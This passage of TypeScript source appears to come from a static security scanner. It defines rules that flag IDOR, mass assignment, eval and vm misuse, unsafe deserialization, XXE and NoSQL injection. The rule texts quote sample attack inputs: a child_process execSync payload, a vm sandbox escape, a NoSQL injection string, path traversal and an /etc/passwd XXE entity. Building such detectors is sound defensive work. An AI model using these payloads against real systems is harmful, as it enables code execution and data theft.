              if (touchesDb && !publicRead && !alreadyChecked && !boundToCaller(fullText, file.content) && (!hasAuthMw || !hasOwnerCheck)) {
                addDetection({
                  node,
                  ruleId: 'BE-BOLA-IDOR',
                  ...((hasAuthMw || httpMethod === 'get') && { reaches: fullText }),
                  vulnFamily: 'bola-idor',
                  title: `Potential Missing Ownership Check (BOLA / IDOR) on Route "${routePath}"`,
                  description: `Route \`${httpMethod.toUpperCase()} ${routePath}\` queries database records by ID without an observable authentication middleware or user-ownership predicate.`,
                  vulnerabilityCategory: 'Broken Object Level Authorization (BOLA / IDOR)',
                  cweId: 'CWE-639',
                  owaspCategory: 'A01:2021 Broken Access Control',
                  severity: 'High',
                  confidence: 'Medium',
                  verificationStatus: 'Needs Review',
                  verificationRationale:
                    'Static AST analysis found no route-level auth middleware or `user_id`/`req.user` filter in this handler. Verify whether router-wide authentication and ownership checks exist elsewhere.',
                  line: nodeLine(node),
                  perspectives: [
                    { perspective: 'user', categoryCode: 'UT-02', categoryName: 'Unauthorised Personal Data Access' },
                    { perspective: 'hacker', categoryCode: 'HT-03', categoryName: 'Access Control Exploitation' },
                    { perspective: 'business', categoryCode: 'BT-04', categoryName: 'Business Data Integrity & Record Manipulation' },
                    { perspective: 'business', categoryCode: 'BT-06', categoryName: 'Customer & Commercial Confidentiality' },
                    { perspective: 'data', categoryCode: 'DT-05', categoryName: 'Data Integrity Weaknesses' },
                  ],
                  userFriendlyExplanation:
                    'This endpoint fetches a record using an ID from the URL (like `/orders/42`) without checking whether the logged-in user actually owns record #42.',
                  technicalExplanation:
                    'When an endpoint queries by user-supplied object identifier (`req.params.id`) without scoping the query by authenticated principal (`AND user_id = $2`), any caller can iterate IDs to read other users’ records.',
                  attackScenario:
                    'An attacker changes `/api/orders/101` to `/api/orders/102`, `/api/orders/103`, and downloads other customers’ private order details.',
                  potentialImpact: 'Large-scale unauthorized access to customer records and regulatory breach.',
                  recommendedRemediation:
                    'Require authenticated session middleware on the route and enforce ownership in the database query (`WHERE id = $1 AND user_id = $2`).',
                  remediationExample: {
                    beforeLabel: 'Owner-scoped query',
                    afterCode:
                      'ordersRouter.get("/:id", requireAuth, async (req, res) => {\n  const result = await pool.query(\n    "SELECT id, status, total FROM orders WHERE id = $1 AND user_id = $2",\n    [req.params.id, req.user.id]\n  );\n  if (!result.rows[0]) return res.status(404).json({ error: "Not found" });\n  res.json(result.rows[0]);\n});',
                  },
                  verificationMethod:
                    'Authenticate as User A and request a resource ID owned by User B; verify the server returns HTTP 403 or 404.',
                  references: [
                    { standard: 'CWE', id: 'CWE-639', label: 'Authorization Bypass Through User-Controlled Key' },
                    { standard: 'OWASP', id: 'API1:2023', label: 'Broken Object Level Authorization' },
                  ],
                  affectedComponents: [`API Route (${routePath})`],
                });
              }
            }
          }

          // 7. Mass assignment via Object.assign(..., req.body)
          if (
            callee?.type === 'MemberExpression' &&
            getMemberName(callee) === 'assign' &&
            nodeText(file.content, callee.object as AstNode) === 'Object' &&
            // The body itself merged in, not single fields picked out of it.
            args.slice(1).some((a) => /(?:^|\.\.\.\s*)(?:req|ctx\.request)\.body\s*(?:[,}]|$)/.test(nodeText(file.content, a)))
          ) {
            addDetection({
              node,
              ruleId: 'BE-MASS-ASSIGNMENT',
              vulnFamily: 'mass-assignment',
              title: 'Mass Assignment via Unfiltered req.body Merge',
              description: '`Object.assign()` merges raw `req.body` directly into a domain object without allowlisting fields.',
              vulnerabilityCategory: 'Mass Assignment / Client-Controlled Trust Boundary',
              cweId: 'CWE-915',
              owaspCategory: 'A01:2021 Broken Access Control',
              severity: 'High',
              confidence: 'Medium',
              verificationStatus: 'Strong Evidence',
              verificationRationale: 'AST confirmed raw `req.body` passed directly into `Object.assign(...)`.',
              line: nodeLine(node),
              perspectives: [
                { perspective: 'user', categoryCode: 'UT-05', categoryName: 'Unauthorised User Actions' },
                { perspective: 'user', categoryCode: 'UT-06', categoryName: 'Financial & Transaction Harm' },
                { perspective: 'hacker', categoryCode: 'HT-03', categoryName: 'Access Control Exploitation' },
                { perspective: 'hacker', categoryCode: 'HT-10', categoryName: 'Business Logic & Race Condition Attacks' },
                { perspective: 'business', categoryCode: 'BT-01', categoryName: 'Financial Loss & Revenue Fraud' },
                { perspective: 'business', categoryCode: 'BT-02', categoryName: 'Business Workflow & Commercial Abuse' },
                { perspective: 'data', categoryCode: 'DT-05', categoryName: 'Data Integrity Weaknesses' },
              ],
              userFriendlyExplanation:
                'Copying every property from `req.body` directly lets a caller inject extra fields you didn’t expect—such as `isAdmin: true` or `totalPrice: 0`.',
              technicalExplanation:
                'Accepting unvalidated request properties into internal models enables parameter tampering and privilege escalation across the client-server trust boundary.',
              attackScenario:
                'An attacker adds `"role": "admin"` or `"totalPrice": 0.01` to the JSON checkout body, bypassing intended authorization or server-side pricing.',
              potentialImpact: 'Privilege escalation, fraudulent purchases, and corrupted database state.',
              recommendedRemediation:
                'Explicitly pick and validate only permitted user-editable fields and compute prices, roles, and permissions strictly on the server.',
              verificationMethod:
                'Send unexpected fields (`isAdmin: true`, `price: 0`) in a test POST request and confirm they are ignored or rejected.',
              references: [{ standard: 'CWE', id: 'CWE-915', label: 'Improperly Controlled Modification of Dynamically-Determined Object Attributes' }],
              affectedComponents: ['API Request Handler'],
            });
          }

          // 8. Stack trace / raw error object sent in res.json()
          if (callee?.type === 'MemberExpression' && getMemberName(callee) === 'json' && args.length >= 1) {
            const argText = nodeText(file.content, args[0]);
            if (/\berr\.stack\b|\berror\.stack\b|\{\s*(?:error|err)\s*:\s*(?:err|error)\s*\}/.test(argText)) {
              addDetection({
                node,
                ruleId: 'BE-ERROR-EXPOSURE',
                vulnFamily: 'raw-error-exposure',
                title: 'Internal Error Object or Stack Trace Returned to Client',
                description: 'HTTP error handler serializes raw exception details or `err.stack` in the API response.',
                vulnerabilityCategory: 'Improper Error Handling & Information Exposure',
                cweId: 'CWE-209',
                owaspCategory: 'A05:2021 Security Misconfiguration',
                severity: 'Low',
                confidence: 'High',
                verificationStatus: 'Confirmed',
                verificationRationale: 'Confirmed raw error/stack serialization in `res.json(...)`.',
                line: nodeLine(node),
                perspectives: [
                  { perspective: 'hacker', categoryCode: 'HT-01', categoryName: 'Reconnaissance & Information Exposure' },
                  { perspective: 'hacker', categoryCode: 'HT-14', categoryName: 'Logging, Monitoring & Exception Abuse' },
                  { perspective: 'infrastructure', categoryCode: 'IT-02', categoryName: 'Unsafe Server Configuration Indicators' },
                ],
                userFriendlyExplanation:
                  'Returning raw server errors or stack traces exposes internal file paths, database error details, and library versions that help attackers map your backend.',
                technicalExplanation:
                  'Verbose exception responses disclose server directory layout, SQL dialect/schema hints, and third-party dependency versions.',
                attackScenario:
                  'An attacker triggers malformed input to read SQL syntax errors and filesystem paths from the JSON error response.',
                potentialImpact: 'Aids reconnaissance and speeds up exploitation of injection or path traversal flaws.',
                recommendedRemediation:
                  'Log full stack traces internally on the server with a correlation ID, and return only a generic client-safe error message.',
                verificationMethod: 'Trigger a 500 error in staging and confirm the HTTP body contains no stack traces or SQL messages.',
                references: [{ standard: 'CWE', id: 'CWE-209', label: 'Generation of Error Message Containing Sensitive Information' }],
                affectedComponents: ['API Error Handling'],
              });
            }
          }
        }

        // 9. Client-controlled sensitive fields destructured from req.body
        if (node.type === 'VariableDeclarator' || node.type === 'ObjectProperty') {
          const id = (node.type === 'ObjectProperty' ? node.key : node.id) as AstNode | undefined;
          const init = (node.type === 'ObjectProperty' ? node.value : node.init) as AstNode | undefined;
          const override = id?.type === 'Identifier' && init ? clientOverride(String(id.name), nodeText(file.content, init)) : null;
          if (override || (node.type === 'VariableDeclarator' && id?.type === 'ObjectPattern' && init && /req\.body\b/.test(nodeText(file.content, init)))) {
            const props = (id!.properties as AstNode[] | undefined) || [];
            const sensitiveFields = override ? [override] : props
              .map((p) => (p.key as AstNode | undefined)?.name)
              .filter(
                (name): name is string =>
                  typeof name === 'string' &&
                  /^(isAdmin|is_admin|role|roles|permissions|totalPrice|price|amount|discount|total|totalAmount|subtotal|discountAmount|shippingCost|shippingFee|paymentStatus|isPaid)$/i.test(name),
              )
              // A price read next to a name and description defines a catalogue entry; it is not a trusted total.
              .filter((name) => !(/^price$/i.test(name) && props.some((p) => /^(?:name|title|description)$/.test(String((p.key as AstNode | undefined)?.name)))));
            if (sensitiveFields.length > 0) {
              const isPaymentOrFinancial = sensitiveFields.some((f) => /^(totalPrice|price|amount|discount|total|totalAmount|subtotal|discountAmount|shippingCost|shippingFee|paymentStatus|isPaid)$/i.test(f));
              const isAuthOrPrivilege = sensitiveFields.some((f) => /^(isAdmin|is_admin|role|roles|permissions)$/i.test(f));
              addDetection({
                node,
                ruleId: 'FS-CLIENT-TRUSTED-SENSITIVE-FIELDS',
                vulnFamily: 'client-controlled-sensitive-values',
                sinkKey: `client-trusted:${sensitiveFields.sort().join(',')}:line:${nodeLine(node)}`,
                title: `Client-Controlled Sensitive Fields Accepted from req.body (${sensitiveFields.join(', ')})`,
                description: `Server handler destructures sensitive authorization or financial attributes (${sensitiveFields.join(', ')}) directly from client-submitted \`req.body\`.`,
                vulnerabilityCategory: 'Client-Server Trust Boundary Violation',
                cweId: 'CWE-602',
                owaspCategory: 'A04:2021 Insecure Design',
                severity: 'High',
                confidence: 'Medium',
                verificationStatus: 'Needs Review',
                verificationRationale:
                  'AST detected security/financial fields read from `req.body`. Confirm these values are recomputed or authorized server-side.',
                line: nodeLine(node),
                perspectives: getRulePerspectives('FS-CLIENT-TRUSTED-SENSITIVE-FIELDS', {
                  isPaymentOrFinancial,
                  isAuthOrPrivilege,
                }),
                userFriendlyExplanation:
                  'Your backend is reading sensitive fields like `totalPrice`, `role`, or `isAdmin` straight from what the browser sent. Attackers can edit browser requests before sending them.',
                technicalExplanation:
                  'Trusting client-supplied pricing, discount, or privilege fields violates server-authoritative state design.',
                attackScenario:
                  'A user intercepts the checkout request in DevTools and changes `totalPrice` to `1` or sets `isAdmin: true`.',
                potentialImpact: 'Direct revenue loss or administrative takeover.',
                recommendedRemediation:
                  'Look up item prices from the server database by product ID and derive roles strictly from verified server-side session records.',
                verificationMethod:
                  'Submit tampered `totalPrice` or `role` payloads and verify server ignores client-supplied values.',
                references: [{ standard: 'CWE', id: 'CWE-602', label: 'Client-Side Enforcement of Server-Side Security' }],
                affectedComponents: ['Client-Server Trust Boundary'],
              });
            }
          }
        }

        // `$where` built as a string away from the query call, e.g. returned by a criteria helper.
        if (
          node.type === 'ObjectProperty' &&
          !reportedWhere.has(node) &&
          ((node.key as AstNode).name === '$where' || getStringValue(node.key as AstNode) === '$where') &&
          /^(?:TemplateLiteral|BinaryExpression)$/.test((node.value as AstNode).type) &&
          !isNumericOnlyString(file.content, node.value as AstNode)
        ) {
          addDetection({
            node,
            ruleId: 'BE-NOSQL-INJECTION',
            vulnFamily: 'nosql-injection',
            sinkKey: `nosql:where:line:${nodeLine(node)}`,
            title: 'MongoDB `$where` Clause Built From a Dynamic String',
            description: 'A `$where` predicate is assembled from non-numeric values. MongoDB runs it as JavaScript.',
            vulnerabilityCategory: 'NoSQL Injection',
            cweId: 'CWE-943',
            owaspCategory: 'A03:2021 Injection',
            severity: 'High',
            confidence: 'Medium',
            verificationStatus: 'Needs Review',
            verificationRationale: 'AST found a dynamically built `$where` string. Confirm no interpolated value is externally controlled.',
            line: nodeLine(node),
            perspectives: getRulePerspectives('BE-NOSQL-INJECTION'),
            userFriendlyExplanation: 'Text placed inside `$where` runs as code in the database.',
            technicalExplanation: 'String-built `$where` predicates allow JavaScript injection into the query evaluator.',
            attackScenario: "An attacker supplies `' || true || '` to match every record.",
            potentialImpact: 'Data exfiltration and denial of service.',
            recommendedRemediation: 'Use standard query operators with type-checked scalar values instead of `$where`.',
            verificationMethod: 'Replace `$where` with operator filters and test with a quoted payload.',
            references: [{ standard: 'CWE', id: 'CWE-943', label: 'Improper Neutralization of Special Elements in Data Query Logic' }],
            affectedComponents: ['NoSQL Database Query'],
          });
        }

        // 9b. Dynamic Code Execution (eval, new Function, vm.runInNewContext/ThisContext, dynamic require/import)
        if (node.type === 'CallExpression' || node.type === 'NewExpression') {
          const callee = node.callee as AstNode | undefined;
          const args = (node.arguments as AstNode[] | undefined) || [];
          const calleeName = callee?.type === 'Identifier' ? String(callee.name) : '';
          const memberName = callee?.type === 'MemberExpression' ? getMemberName(callee) : null;
          const objName = callee?.type === 'MemberExpression' ? nodeText(file.content, callee.object as AstNode) : '';
          const line = nodeLine(node);

          // eval(expr)
          if (node.type === 'CallExpression' && calleeName === 'eval' && args.length >= 1 && !isConstantLiteralExpr(args[0])) {
            const directUntrusted = hasDirectUntrustedRequestRef(file.content, args[0]);
            addDetection({
              node,
              ruleId: 'BE-DYNAMIC-CODE-EXEC',
              vulnFamily: 'dynamic-code-execution',
              sinkKey: `exec:eval:line:${line}`,
              title: 'Dynamic Code Execution via `eval()`',
              description: 'Non-constant expression passed to JavaScript `eval()`, enabling arbitrary code execution if attacker-controlled.',
              vulnerabilityCategory: 'Code Injection & Dynamic Execution',
              cweId: 'CWE-95',
              owaspCategory: 'A03:2021 Injection',
              severity: directUntrusted ? 'Critical' : 'High',
              confidence: directUntrusted ? 'High' : 'Medium',
              verificationStatus: directUntrusted ? 'Strong Evidence' : 'Needs Review',
              verificationRationale: directUntrusted
                ? 'AST confirmed untrusted HTTP request input passed directly into `eval()`.'
                : 'AST detected non-literal expression passed to `eval()`. Verify whether input can be influenced externally.',
              line,
              perspectives: getRulePerspectives('BE-DYNAMIC-CODE-EXEC', { isFrontend: false }),
              userFriendlyExplanation:
                '`eval()` runs any text string as live JavaScript code. If an attacker can control even part of that string, they take complete control of your server.',
              technicalExplanation:
                'Evaluating dynamic strings inside the Node.js V8 runtime allows arbitrary code execution with full process and filesystem privileges.',
              attackScenario:
                'An attacker submits `process.mainModule.require("child_process").execSync("id")` into a formula or expression parameter evaluated by `eval()`.',
              potentialImpact: 'Remote Code Execution (RCE), server takeover, and full data compromise.',
              recommendedRemediation:
                'Replace `eval()` with `JSON.parse()` for data or a strict safe expression parser (e.g., an explicit AST allowlist evaluator).',
              verificationMethod: 'Remove `eval()` and verify dynamic expressions are parsed safely without executing arbitrary JS.',
              references: [
                { standard: 'CWE', id: 'CWE-95', label: 'Improper Neutralization of Directives in Dynamically Evaluated Code (Eval Injection)' },
                { standard: 'OWASP', id: 'A03:2021', label: 'Injection' },
              ],
              affectedComponents: ['Dynamic Code Evaluator'],
            });
          }

          // new Function(...) / Function(...)
          if (calleeName === 'Function' && args.length >= 1 && args.some((a) => !isConstantLiteralExpr(a))) {
            const directUntrusted = args.some((a) => hasDirectUntrustedRequestRef(file.content, a));
            addDetection({
              node,
              ruleId: 'BE-DYNAMIC-CODE-EXEC',
              vulnFamily: 'dynamic-code-execution',
              sinkKey: `exec:Function:line:${line}`,
              title: 'Dynamic Code Compilation via `new Function()`',
              description: 'Non-constant code body passed to the `Function` constructor, which compiles and executes arbitrary JavaScript.',
              vulnerabilityCategory: 'Code Injection & Dynamic Execution',
              cweId: 'CWE-95',
              owaspCategory: 'A03:2021 Injection',
              severity: directUntrusted ? 'Critical' : 'High',
              confidence: directUntrusted ? 'High' : 'Medium',
              verificationStatus: directUntrusted ? 'Strong Evidence' : 'Needs Review',
              verificationRationale: directUntrusted
                ? 'AST confirmed untrusted request input passed into `new Function()`.'
                : 'AST detected dynamic argument passed to `Function` constructor. Confirm input cannot be attacker-controlled.',
              line,
              perspectives: getRulePerspectives('BE-DYNAMIC-CODE-EXEC', { isFrontend: false }),
              userFriendlyExplanation:
                'Creating functions dynamically with `new Function(...)` executes arbitrary JavaScript strings just like `eval()`.',
              technicalExplanation:
                'The `Function` constructor compiles dynamic strings into executable code in the global scope, allowing RCE when untrusted input reaches it.',
              attackScenario: 'An attacker supplies a crafted rule expression that accesses `process.env` or executes shell commands.',
              potentialImpact: 'Remote Code Execution and credential exfiltration.',
              recommendedRemediation: 'Use declarative configuration maps or a safe sandboxed expression parser instead of `new Function()`.',
              verificationMethod: 'Confirm `new Function()` is eliminated from request-handling paths.',
              references: [{ standard: 'CWE', id: 'CWE-95', label: 'Eval Injection' }],
              affectedComponents: ['Dynamic Code Evaluator'],
            });
          }

          // vm.runInNewContext / vm.runInThisContext / vm.runInContext / new vm.Script
          if (
            memberName &&
            ['runInNewContext', 'runInThisContext', 'runInContext', 'Script'].includes(memberName) &&
            /\bvm\b/i.test(objName) &&
            args.length >= 1 &&
            !isConstantLiteralExpr(args[0])
          ) {
            const directUntrusted = hasDirectUntrustedRequestRef(file.content, args[0]);
            addDetection({
              node,
              ruleId: 'BE-DYNAMIC-CODE-EXEC',
              vulnFamily: 'dynamic-code-execution',
              sinkKey: `exec:vm.${memberName}:line:${line}`,
              title: `Unsafe Dynamic Execution in Node.js \`vm.${memberName}()\``,
              description: `Dynamic code string executed via Node.js \`vm.${memberName}()\`. The built-in \`vm\` module is NOT a security sandbox and can be escaped to achieve RCE.`,
              vulnerabilityCategory: 'Code Injection & Sandbox Escape',
              cweId: 'CWE-95',
              owaspCategory: 'A03:2021 Injection',
              severity: directUntrusted ? 'Critical' : 'High',
              confidence: directUntrusted ? 'High' : 'Medium',
              verificationStatus: directUntrusted ? 'Strong Evidence' : 'Needs Review',
              verificationRationale: directUntrusted
                ? `AST confirmed untrusted request data passed into \`vm.${memberName}()\`.`
                : `AST detected dynamic code execution via \`vm.${memberName}()\`. Node.js documentation explicitly warns \`vm\` is not a security boundary.`,
              line,
              perspectives: getRulePerspectives('BE-DYNAMIC-CODE-EXEC', { isFrontend: false }),
              userFriendlyExplanation:
                'Node.js’s built-in `vm` module does not isolate untrusted code safely—attackers can escape the context in one line via prototype constructors and run commands on your server.',
              technicalExplanation:
                'Using `this.constructor.constructor("return process")()` inside `vm.runInNewContext` escapes the V8 context and regains full host `process` access.',
              attackScenario:
                'An attacker submits a user-defined script that traverses the prototype chain out of the `vm` context to spawn a reverse shell.',
              potentialImpact: 'Full host Remote Code Execution despite using `vm`.',
              recommendedRemediation:
                'Never execute untrusted JavaScript in `node:vm`. Use a strict non-JS DSL or OS-level isolation (containers/microVMs/isolated-vm with strict limits).',
              verificationMethod: 'Verify untrusted code is never passed to `node:vm`.',
              references: [{ standard: 'CWE', id: 'CWE-95', label: 'Eval Injection' }],
              affectedComponents: ['Node.js VM Runtime'],
            });
          }

          // Dynamic require(expr) or import(expr)
          if (
            node.type === 'CallExpression' &&
            (calleeName === 'require' || callee?.type === 'Import') &&
            args.length >= 1 &&
            // A module name computed from the project's own values is ordinary code; the taint engine reports input that arrives indirectly.
            hasDirectUntrustedRequestRef(file.content, args[0])
          ) {
            const label = callee?.type === 'Import' ? 'import()' : 'require()';
            addDetection({
              node,
              ruleId: 'BE-DYNAMIC-CODE-EXEC',
              vulnFamily: 'dynamic-module-load',
              sinkKey: `exec:dynamic-module:line:${line}`,
              title: `Dynamic Module Loading via Non-Literal \`${label}\``,
              description: `Module specifier passed to \`${label}\` is computed dynamically at runtime instead of a static literal.`,
              vulnerabilityCategory: 'Unsafe Dynamic Module Loading',
              cweId: 'CWE-95',
              owaspCategory: 'A03:2021 Injection',
              severity: 'High',
              confidence: 'High',
              verificationStatus: 'Strong Evidence',
              verificationRationale: `AST confirmed untrusted HTTP request input controlling dynamic \`${label}\` module path.`,
              line,
              perspectives: getRulePerspectives('BE-DYNAMIC-CODE-EXEC', { isFrontend: false }),
              userFriendlyExplanation:
                `Loading files dynamically with \`${label}\` lets an attacker load arbitrary server modules or uploaded scripts if they can influence the module path.`,
              technicalExplanation:
                'Dynamic module resolution with attacker-influenced paths enables arbitrary module execution and path traversal.',
              attackScenario: 'An attacker passes `../../uploads/payload.js` as a plugin name to execute arbitrary JavaScript on the server.',
              potentialImpact: 'Arbitrary code execution via module loading.',
              recommendedRemediation:
                'Map allowed plugin names explicitly through a static lookup object (`const PLUGINS = { csv: () => import("./csv") }`) instead of dynamic paths.',
              verificationMethod: 'Confirm all dynamic `require()`/`import()` calls use an explicit static allowlist.',
              references: [{ standard: 'CWE', id: 'CWE-95', label: 'Eval Injection' }],
              affectedComponents: ['Module Loader'],
            });
          }

          // 9c. Unsafe Deserialization (node-serialize unserialize, js-yaml unsafeLoad / load without safe schema, cryo.parse, funcster)
          if (node.type === 'CallExpression' && args.length >= 1 && !isConstantLiteralExpr(args[0])) {
            const fullCallee = nodeText(file.content, callee);
            const isNodeSerialize =
              (memberName === 'unserialize' || calleeName === 'unserialize') &&
              (/\b(?:node-serialize|serialize)\b/i.test(file.content) || /serialize/i.test(objName) || calleeName === 'unserialize');
            const isYamlUnsafeLoad =
              (memberName === 'unsafeLoad' || calleeName === 'unsafeLoad') && /\byaml\b/i.test(fullCallee + ' ' + file.content);
            const isYamlLoad =
              (memberName === 'load' || calleeName === 'load') &&
              /\b(?:js-yaml|yaml)\b/i.test(objName + ' ' + file.content) &&
              (/(?:^|\.)(?:yaml|jsyaml|jsYaml)\.load$/.test(fullCallee) ||
                (fullCallee === 'load' &&
                  /(?:import\s*(?:[\w$]+\s*,\s*)?\{[^}]*\bload\b[^}]*\}\s*from\s*|\{[^}]*\bload\b[^}]*\}\s*=\s*require\(\s*)['"](?:js-yaml|yaml)['"]/.test(file.content)));
            const isSafeYamlSchema =
              args.length >= 2 &&
              /\b(?:JSON_SCHEMA|FAILSAFE_SCHEMA|CORE_SCHEMA)\b/.test(nodeText(file.content, args[1]));
            const isExplicitUnsafeYamlSchema =
              args.length >= 2 && /\b(?:DEFAULT_FULL_SCHEMA|FULL_SCHEMA)\b/.test(nodeText(file.content, args[1]));
            const isCryoOrFuncster =
              (memberName === 'parse' && /\bcryo\b/i.test(objName)) ||
              (memberName === 'deepDeserialize' && /\bfuncster\b/i.test(objName + ' ' + file.content));

            if (isNodeSerialize || isYamlUnsafeLoad || (isYamlLoad && !isSafeYamlSchema) || isCryoOrFuncster) {
              const directUntrusted = hasDirectUntrustedRequestRef(file.content, args[0]);
              const deserApi = isNodeSerialize
                ? 'node-serialize unserialize()'
                : isYamlUnsafeLoad
                  ? 'js-yaml unsafeLoad()'
                  : isYamlLoad
                    ? 'js-yaml load()'
                    : fullCallee;
              const isCriticalDeser = isNodeSerialize || isYamlUnsafeLoad || isExplicitUnsafeYamlSchema || isCryoOrFuncster;
              addDetection({
                node,
                ruleId: 'BE-UNSAFE-DESERIALIZATION',
                vulnFamily: 'unsafe-deserialization',
                sinkKey: `deser:${memberName || calleeName}:line:${line}`,
                title: `Unsafe Deserialization via \`${deserApi}\``,
                description: isYamlLoad && !isExplicitUnsafeYamlSchema
                  ? 'YAML deserialization via `yaml.load()` without restricting to `JSON_SCHEMA` or `FAILSAFE_SCHEMA` can instantiate unsafe YAML types in legacy `js-yaml` versions or custom schemas.'
                  : `Dangerous deserialization call \`${deserApi}\` can execute embedded functions or instantiate arbitrary objects from serialized input.`,
                vulnerabilityCategory: 'Unsafe Deserialization',
                cweId: 'CWE-502',
                owaspCategory: 'A08:2021 Software and Data Integrity Failures',
                severity: isCriticalDeser ? (directUntrusted ? 'Critical' : 'High') : directUntrusted ? 'High' : 'Medium',
                confidence: isCriticalDeser || directUntrusted ? 'High' : 'Medium',
                verificationStatus: isCriticalDeser && directUntrusted ? 'Strong Evidence' : isCriticalDeser ? 'Strong Evidence' : 'Needs Review',
                verificationRationale: isCriticalDeser
                  ? `AST confirmed inherently unsafe deserialization API \`${deserApi}\` with non-literal input.`
                  : `AST detected \`${deserApi}\` without an explicit safe schema (\`JSON_SCHEMA\` / \`FAILSAFE_SCHEMA\`). Confirm \`js-yaml\` version (>= 4) and input trust boundary.`,
                line,
                perspectives: getRulePerspectives('BE-UNSAFE-DESERIALIZATION'),
                userFriendlyExplanation:
                  `Libraries like \`node-serialize\` or unsafe YAML loaders can execute hidden JavaScript functions embedded inside serialized data, turning an ordinary API input into instant server takeover.`,
                technicalExplanation:
                  `Deserializing untrusted payloads with \`${deserApi}\` permits IIFE execution (\`$$ND_FUNC$$\`) or unsafe YAML tag instantiation (\`!!js/function\`), whereas standard \`JSON.parse()\` only creates plain data values.`,
                attackScenario:
                  'An attacker sends a crafted serialized cookie or YAML payload containing an immediately-invoked function tag that runs OS commands during deserialization.',
                potentialImpact: 'Remote Code Execution (RCE) and arbitrary object/prototype manipulation.',
                recommendedRemediation:
                  'Replace unsafe serializers with `JSON.parse()` + schema validation (Zod/Ajv). For YAML, upgrade `js-yaml` >= 4 and pass `{ schema: yaml.JSON_SCHEMA }`.',
                remediationExample: {
                  beforeLabel: 'Safe YAML / JSON parsing',
                  afterCode: 'import yaml from "js-yaml";\nconst config = yaml.load(rawYaml, { schema: yaml.JSON_SCHEMA });',
                },
                verificationMethod: 'Confirm `node-serialize` is removed and YAML parsing specifies `JSON_SCHEMA` or `FAILSAFE_SCHEMA`.',
                references: [
                  { standard: 'CWE', id: 'CWE-502', label: 'Deserialization of Untrusted Data' },
                  { standard: 'OWASP', id: 'A08:2021', label: 'Software and Data Integrity Failures' },
                ],
                affectedComponents: ['Serialization / Parsing Layer'],
              });
            }
          }

          // XML parsed with external entity substitution switched on (libxmljs).
          if (
            node.type === 'CallExpression' &&
            /^parseXml(?:String)?$/.test(memberName || calleeName) &&
            args[0] && !isConstantLiteralExpr(args[0]) &&
            args[1]?.type === 'ObjectExpression' &&
            ((args[1].properties as AstNode[]) || []).some(
              (p) => (p.key as AstNode | undefined)?.name === 'noent' && (p.value as AstNode).value === true,
            )
          ) {
            addDetection({
              node,
              ruleId: 'BE-XXE',
              vulnFamily: 'xml-external-entity',
              sinkKey: `xxe:line:${line}`,
              title: 'XML External Entity Expansion Enabled (`noent: true`)',
              description: 'XML parsed with `noent: true`, which resolves external entities declared by the document.',
              vulnerabilityCategory: 'XML External Entity (XXE)',
              cweId: 'CWE-611',
              owaspCategory: 'A05:2021 Security Misconfiguration',
              severity: 'High',
              confidence: 'Medium',
              verificationStatus: 'Needs Review',
              verificationRationale: 'AST confirmed `noent: true` on a non-constant XML document.',
              line,
              perspectives: getRulePerspectives('BE-XXE'),
              userFriendlyExplanation: 'A crafted XML file can make the server read its own files and send them back.',
              technicalExplanation: '`noent` substitutes entities, including `SYSTEM` entities pointing at files or URLs.',
              attackScenario: 'An attacker uploads XML declaring an entity for `file:///etc/passwd`.',
              potentialImpact: 'Local file disclosure and server-side request forgery.',
              recommendedRemediation: 'Remove `noent: true` and reject documents that declare a DTD.',
              verificationMethod: 'Submit an external entity payload and confirm it is not expanded.',
              references: [{ standard: 'CWE', id: 'CWE-611', label: 'Improper Restriction of XML External Entity Reference' }],
              affectedComponents: ['XML Parser'],
            });
          }

          // 9d. NoSQL Injection (MongoDB / Mongoose query filters & $where)
          if (node.type === 'CallExpression' && memberName && (NOSQL_QUERY_METHODS.has(memberName) || memberName === 'aggregate')) {
            const firstArg = args[0];
            // Never confuse Array.prototype.find(item => ...) with MongoDB Collection.find(filter)
            const isCallbackArg =
              firstArg?.type === 'ArrowFunctionExpression' || firstArg?.type === 'FunctionExpression';
            const fileHasMongoContext =
              /\b(?:mongoose|mongodb|MongoClient|Schema|ObjectId|collection|Model)\b/i.test(file.content) ||
              /(?:User|Account|Order|Product|Session|Document|Model|Collection|Db|db|col)\b/.test(objName);

            const isSqlOrmWhereQuery =
              firstArg?.type === 'ObjectExpression' &&
              ((firstArg.properties as AstNode[] | undefined) || []).some(
                (p) =>
                  p.type === 'ObjectProperty' &&
                  ((p.key as AstNode | undefined)?.name === 'where' ||
                    getStringValue(p.key as AstNode) === 'where'),
              ) &&
              !/\b(?:mongoose|mongodb|MongoClient)\b/i.test(file.content) &&
              !/\$where\b/.test(nodeText(file.content, firstArg));

            if (firstArg && !isCallbackArg && !isSqlOrmWhereQuery && !isConstantLiteralExpr(firstArg) && (memberName !== 'find' || fileHasMongoContext)) {
              const filterText = nodeText(file.content, firstArg);

              // Case 1: $where operator with non-literal expression
              if (firstArg.type === 'ObjectExpression') {
                const props = (firstArg.properties as AstNode[] | undefined) || [];
                const whereProp = props.find(
                  (p) => p.type === 'ObjectProperty' && ((p.key as AstNode | undefined)?.name === '$where' || getStringValue(p.key as AstNode) === '$where'),
                );
                if (whereProp && !isConstantLiteralExpr(whereProp.value as AstNode)) {
                  reportedWhere.add(whereProp);
                  addDetection({
                    node,
                    ruleId: 'BE-NOSQL-INJECTION',
                    vulnFamily: 'nosql-injection',
                    sinkKey: `nosql:${memberName}:line:${line}`,
                    title: `NoSQL JavaScript Injection via MongoDB \`$where\` Operator in \`.${memberName}()\``,
                    description: `Dynamic expression passed to MongoDB \`$where\` inside \`.${memberName}()\`, which executes JavaScript on the database server.`,
                    vulnerabilityCategory: 'NoSQL Injection',
                    cweId: 'CWE-943',
                    owaspCategory: 'A03:2021 Injection',
                    severity: 'Critical',
                    confidence: 'High',
                    verificationStatus: 'Strong Evidence',
                    verificationRationale: 'AST confirmed non-literal expression in MongoDB `$where` query clause.',
                    line,
                    perspectives: getRulePerspectives('BE-NOSQL-INJECTION'),
                    userFriendlyExplanation:
                      'MongoDB’s `$where` operator runs JavaScript inside the database engine. Putting dynamic or user-supplied values inside `$where` lets attackers inject database code.',
                    technicalExplanation:
                      'Building `$where` predicates with dynamic strings allows arbitrary JavaScript execution within MongoDB’s query evaluator and full query logic bypass.',
                    attackScenario:
                      'An attacker injects `\' || true || \'` or a sleep loop into the `$where` expression to dump records or cause database DoS.',
                    potentialImpact: 'Authentication bypass, full collection exfiltration, and database denial of service.',
                    recommendedRemediation:
                      'Eliminate `$where` and express filters using standard MongoDB query operators with validated scalar values.',
                    verificationMethod: 'Replace `$where` with declarative equality filters and validate types with Zod or `String()`.',
                    references: [
                      { standard: 'CWE', id: 'CWE-943', label: 'Improper Neutralization of Special Elements in Data Query Logic' },
